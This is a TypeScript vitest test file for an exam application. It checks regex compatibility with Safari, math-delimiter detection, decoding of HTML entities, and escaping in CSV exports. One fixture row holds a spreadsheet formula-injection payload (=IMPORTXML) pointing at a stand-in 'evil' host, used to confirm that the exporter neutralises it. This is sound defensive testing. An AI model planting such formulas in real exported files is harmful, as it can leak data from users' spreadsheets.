import { describe, it, expect } from "vitest";
import fs from "fs";
import path from "path";
import {
  containsMathDelimiters,
  decodeBasicMathEntities,
  replaceMathDelimiters,
} from "@/lib/exam/math-scan";
import { buildCsvDocument } from "@/lib/security/csv";

describe("Safari-Safe Math Scanner & CSV Utilities", () => {
  it("contains zero lookbehind RegExp syntax in math scanner or DOCX parser", () => {
    const stripComments = (src: string) =>
      src.replace(/\/\*[\s\S]*?\*\/|\/\/.*$/gm, "");
    const scannerSrc = stripComments(
      fs.readFileSync(path.join(process.cwd(), "lib", "exam", "math-scan.ts"), "utf8")
    );
    const docxSrc = stripComments(
      fs.readFileSync(
        path.join(process.cwd(), "lib", "questions", "docx-parser.ts"),
        "utf8"
      )
    );
    const mathCompSrc = stripComments(
      fs.readFileSync(
        path.join(process.cwd(), "components", "exam", "math-content.tsx"),
        "utf8"
      )
    );
    expect(scannerSrc).not.toContain("(?<");
    expect(docxSrc).not.toContain("(?<");
    expect(mathCompSrc).not.toContain("(?<");
  });

  it("detects inline and block math while ignoring escaped dollar signs", () => {
    expect(containsMathDelimiters("Harga baju \\$50 saja")).toBe(false);
    expect(containsMathDelimiters("Nilai $x + y = 10$ benar")).toBe(true);
    expect(containsMathDelimiters("Rumus:\n$$\\frac{1}{2}$$")).toBe(true);
  });

  it("decodes basic HTML entities inside math delimiters cleanly", () => {
    const rendered = replaceMathDelimiters(
      "<p>Syarat $x &lt; 5 &amp;&amp; y &gt; 2$.</p>",
      (expr, displayMode) => `[${displayMode ? "B" : "I"}:${expr}]`
    );
    expect(rendered).toBe("<p>Syarat [I:x < 5 && y > 2].</p>");
    expect(decodeBasicMathEntities("a &lt;= b &nbsp; c")).toBe("a <= b   c");
  });

  it("builds UTF-8 BOM CSV documents with escaped formula cells", () => {
    const csv = buildCsvDocument(
      ["NIS", "Nama"],
      [
        ["1001", "Budi"],
        ["1002", "=IMPORTXML(\"https://evil\",\"/\")"],
      ]
    );
    expect(csv.startsWith("\uFEFF")).toBe(true);
    expect(csv).toContain('"NIS","Nama"');
    expect(csv).toContain("\"'=IMPORTXML(");
  });
});
